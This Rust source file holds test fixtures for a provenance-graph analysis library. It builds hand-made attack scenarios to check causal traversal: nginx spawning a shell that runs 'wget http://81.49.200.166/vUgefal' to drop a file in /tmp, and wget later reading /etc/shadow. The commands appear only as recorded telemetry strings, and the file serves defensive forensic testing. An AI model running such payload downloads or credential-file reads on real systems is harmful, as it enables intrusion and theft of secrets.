//! Hand-built provenance scenarios.
//!
//! Each scenario pins exactly one claim from the design spec. They are built
//! through `GraphBuilder`'s public API rather than parsed from telemetry, so
//! they stay independent of any adapter.

use aetia_graph::{Graph, GraphBuilder, PushOutcome};
use aetia_model::{EdgeKind, EntityId, EntityRef, Event, NodeAttrs, NodeKind, Timestamp};

pub const NET: u128 = 0x01;
pub const NGINX: u128 = 0x02;
pub const SH: u128 = 0x03;
pub const WGET: u128 = 0x04;
pub const DROPPED: u128 = 0x05;
pub const SHADOW: u128 = 0x06;
pub const SECOND_DROPPED: u128 = 0x07;
pub const READER: u128 = 0x08;
pub const NOISY: u128 = 0x09;
pub const OPERATOR: u128 = 0x0a;
pub const SECOND_NET: u128 = 0x0b;
pub const SECOND_PROC: u128 = 0x0c;
pub const SHARED_FILE: u128 = 0x0d;

fn process(id: u128, pid: u32, cmdline: &str, exe: &str) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::Process);
    r.attrs = NodeAttrs {
        pid: Some(pid),
        cmdline: Some(cmdline.to_string()),
        exe_path: Some(exe.to_string()),
        ..NodeAttrs::default()
    };
    r
}

fn file(id: u128, path: &str) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::File);
    r.attrs = NodeAttrs {
        path: Some(path.to_string()),
        ..NodeAttrs::default()
    };
    r
}

fn endpoint(id: u128, addr: &str, port: u16) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::NetworkEndpoint);
    r.attrs = NodeAttrs {
        remote_addr: Some(addr.to_string()),
        remote_port: Some(port),
        ..NodeAttrs::default()
    };
    r
}

fn push(b: &mut GraphBuilder, ts: i64, kind: EdgeKind, src: EntityRef, dst: EntityRef, off: u64) {
    let outcome = b.push(Event {
        ts: Timestamp(ts),
        kind,
        src,
        dst,
        source_offset: off,
    });
    assert!(
        matches!(outcome, PushOutcome::Accepted(_)),
        "fixture event was rejected: {outcome:?}"
    );
}

/// The motivating scenario from the spec: an inbound connection reaches nginx,
/// which spawns a shell, which spawns wget, which writes the dropped file.
pub fn wget_drop() -> Graph {
    let mut b = GraphBuilder::new("fixture", "wget-drop");
    let net = || endpoint(NET, "81.49.200.166", 80);
    let nginx = || {
        process(
            NGINX,
            4721,
            "nginx: worker process",
            "/usr/local/sbin/nginx",
        )
    };
    let sh = || {
        process(
            SH,
            4988,
            "/bin/sh -c wget http://81.49.200.166/vUgefal",
            "/bin/sh",
        )
    };
    let wget = || {
        process(
            WGET,
            4991,
            "wget http://81.49.200.166/vUgefal",
            "/usr/bin/wget",
        )
    };
    let dropped = || file(DROPPED, "/tmp/vUgefal");

    push(&mut b, 1_000, EdgeKind::Recv, net(), nginx(), 18_402_119);
    push(&mut b, 2_000, EdgeKind::Spawn, nginx(), sh(), 18_419_006);
    push(&mut b, 3_000, EdgeKind::Spawn, sh(), wget(), 18_419_112);
    push(
        &mut b,
        4_000,
        EdgeKind::Write,
        wget(),
        dropped(),
        18_429_372,
    );
    b.freeze()
}

/// The decisive fixture. wget writes the file at t=4000 and only afterwards
/// reads /etc/shadow at t=5000. A time-respecting `why(/tmp/vUgefal)` must not
/// contain the secret; a time-blind one will.
pub fn false_dependency() -> Graph {
    let mut b = GraphBuilder::new("fixture", "false-dependency");
    let wget = || process(WGET, 4991, "wget http://host/vUgefal", "/usr/bin/wget");
    let dropped = || file(DROPPED, "/tmp/vUgefal");
    let shadow = || file(SHADOW, "/etc/shadow");

    push(&mut b, 4_000, EdgeKind::Write, wget(), dropped(), 1);
    push(&mut b, 5_000, EdgeKind::Read, shadow(), wget(), 2);
    b.freeze()
}

/// One filesystem path, two object identities, as happens when a path is
/// deleted and re-created. Both must be explained, never collapsed.
pub fn recreated_path() -> Graph {
    let mut b = GraphBuilder::new("fixture", "recreated-path");
    let wget = || process(WGET, 4991, "wget http://host/vUgefal", "/usr/bin/wget");
    let first = || file(DROPPED, "/tmp/vUgefal");
    let second = || file(SECOND_DROPPED, "/tmp/vUgefal");

    push(&mut b, 1_000, EdgeKind::Write, wget(), first(), 1);
    push(&mut b, 2_000, EdgeKind::Delete, wget(), first(), 2);
    push(&mut b, 3_000, EdgeKind::Create, wget(), second(), 3);
    push(&mut b, 4_000, EdgeKind::Write, wget(), second(), 4);
    b.freeze()
}

/// Forty thousand reads of one file by one process. The graph keeps every
/// edge; only the display layer may collapse them.
pub fn read_storm() -> Graph {
    let mut b = GraphBuilder::new("fixture", "read-storm");
    for i in 0..40_000u64 {
        push(
            &mut b,
            1_000 + i as i64,
            EdgeKind::Read,
            file(NOISY, "/var/log/messages"),
            process(READER, 700, "tail -f /var/log/messages", "/usr/bin/tail"),
            i,
        );
    }
    b.freeze()
}

/// Mutual influence: the process writes the file, later reads it back, writes
/// again. A traversal must terminate and must not repeat a node.
pub fn cycle() -> Graph {
    let mut b = GraphBuilder::new("fixture", "cycle");
    let p = || process(READER, 900, "cache-daemon", "/usr/bin/cache-daemon");
    let f = || file(SHARED_FILE, "/var/cache/state");

    push(&mut b, 1_000, EdgeKind::Write, p(), f(), 1);
    push(&mut b, 2_000, EdgeKind::Read, f(), p(), 2);
    push(&mut b, 3_000, EdgeKind::Write, p(), f(), 3);
    push(&mut b, 4_000, EdgeKind::Read, f(), p(), 4);
    b.freeze()
}

/// Two independent entry points converge on one artifact. Both must be
/// classified as roots and neither dropped.
pub fn multi_root() -> Graph {
    let mut b = GraphBuilder::new("fixture", "multi-root");
    let net_a = || endpoint(NET, "81.49.200.166", 80);
    let net_b = || endpoint(SECOND_NET, "10.0.0.9", 443);
    let proc_a = || process(WGET, 4991, "wget http://81.49.200.166/x", "/usr/bin/wget");
    let proc_b = || {
        process(
            SECOND_PROC,
            5100,
            "curl https://10.0.0.9/y",
            "/usr/bin/curl",
        )
    };
    let shared = || file(SHARED_FILE, "/tmp/staged");

    push(&mut b, 1_000, EdgeKind::Recv, net_a(), proc_a(), 1);
    push(&mut b, 2_000, EdgeKind::Recv, net_b(), proc_b(), 2);
    push(&mut b, 3_000, EdgeKind::Write, proc_a(), shared(), 3);
    push(&mut b, 4_000, EdgeKind::Write, proc_b(), shared(), 4);
    b.freeze()
}

pub fn all() -> Vec<(&'static str, Graph)> {
    vec![
        ("wget-drop", wget_drop()),
        ("false-dependency", false_dependency()),
        ("recreated-path", recreated_path()),
        ("read-storm", read_storm()),
        ("cycle", cycle()),
        ("multi-root", multi_root()),
    ]
}

/// Write every scenario into `dir` as `<name>.aetia`.
pub fn write_all(dir: &std::path::Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dir)?;
    for (name, graph) in all() {
        graph
            .write_snapshot(&dir.join(format!("{name}.aetia")))
            .map_err(|e| std::io::Error::other(e.to_string()))?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use aetia_model::{EdgeKind, EntityId, NodeKind};

    #[test]
    fn wget_drop_is_the_five_node_chain_from_the_spec() {
        let g = wget_drop();
        assert_eq!(g.counts().nodes, 5, "endpoint, nginx, sh, wget, file");
        assert_eq!(g.counts().edges, 4);

        let file = g.node_by_entity(EntityId(DROPPED)).expect("dropped file");
        assert_eq!(g.node(file).kind(), NodeKind::File);
        assert_eq!(g.node(file).path(), Some("/tmp/vUgefal"));

        let net = g.node_by_entity(EntityId(NET)).expect("endpoint");
        assert_eq!(g.node(net).kind(), NodeKind::NetworkEndpoint);
        assert_eq!(
            g.incoming(net, aetia_model::Timestamp(i64::MAX)).count(),
            0,
            "the entry point has no incoming edge, so it is a structural root"
        );
    }

    /// The decisive fixture. A time-blind traversal returns `/etc/shadow` as
    /// an ancestor of the written file; a time-respecting one does not.
    #[test]
    fn false_dependency_reads_the_secret_after_the_write() {
        let g = false_dependency();
        let shadow = g.node_by_entity(EntityId(SHADOW)).expect("shadow");
        let dropped = g.node_by_entity(EntityId(DROPPED)).expect("dropped");

        let write_ts = g.node(dropped).last_ts();
        let read_ts = g.node(shadow).first_ts();
        assert!(
            read_ts > write_ts,
            "the secret must be read strictly after the write, or the fixture proves nothing"
        );
    }

    #[test]
    fn recreated_path_maps_one_path_to_two_nodes() {
        let g = recreated_path();
        assert_eq!(g.nodes_by_path("/tmp/vUgefal").len(), 2);
    }

    #[test]
    fn read_storm_keeps_every_duplicate_edge() {
        let g = read_storm();
        assert_eq!(g.counts().nodes, 2);
        assert_eq!(g.counts().edges, 40_000);
        assert_eq!(g.report().duplicate_edges, 39_999);
    }

    #[test]
    fn cycle_has_mutual_influence_between_a_process_and_a_file() {
        let g = cycle();
        assert_eq!(g.counts().nodes, 2);
        assert_eq!(g.counts().edges, 4, "write, read, write, read");
    }

    #[test]
    fn multi_root_has_two_independent_entry_points() {
        let g = multi_root();
        let roots: Vec<_> = (0..g.counts().nodes as u32)
            .map(aetia_model::NodeId)
            .filter(|n| g.incoming(*n, aetia_model::Timestamp(i64::MAX)).count() == 0)
            .collect();
        assert_eq!(roots.len(), 2);
    }

    #[test]
    fn all_scenarios_are_named_and_distinct() {
        let names: Vec<&str> = all().iter().map(|(n, _)| *n).collect();
        assert_eq!(
            names,
            vec![
                "wget-drop",
                "false-dependency",
                "recreated-path",
                "read-storm",
                "cycle",
                "multi-root"
            ]
        );
    }

    #[test]
    fn every_scenario_survives_a_snapshot_round_trip() {
        let dir = std::env::temp_dir().join("aetia-fixtures-roundtrip");
        std::fs::create_dir_all(&dir).unwrap();
        write_all(&dir).expect("write");
        for (name, built) in all() {
            let opened = aetia_graph::Graph::open(&dir.join(format!("{name}.aetia")))
                .unwrap_or_else(|e| panic!("{name}: {e}"));
            assert_eq!(opened.counts(), built.counts(), "{name}");
        }
    }

    #[test]
    fn edge_kinds_used_by_wget_drop_are_the_spec_chain() {
        let g = wget_drop();
        let mut kinds: Vec<EdgeKind> = (0..g.counts().edges as u32)
            .map(|i| g.edge(aetia_model::EdgeId(i)).kind())
            .collect();
        kinds.sort_unstable();
        let mut want = vec![
            EdgeKind::Recv,
            EdgeKind::Spawn,
            EdgeKind::Spawn,
            EdgeKind::Write,
        ];
        want.sort_unstable();
        assert_eq!(kinds, want);
    }
}
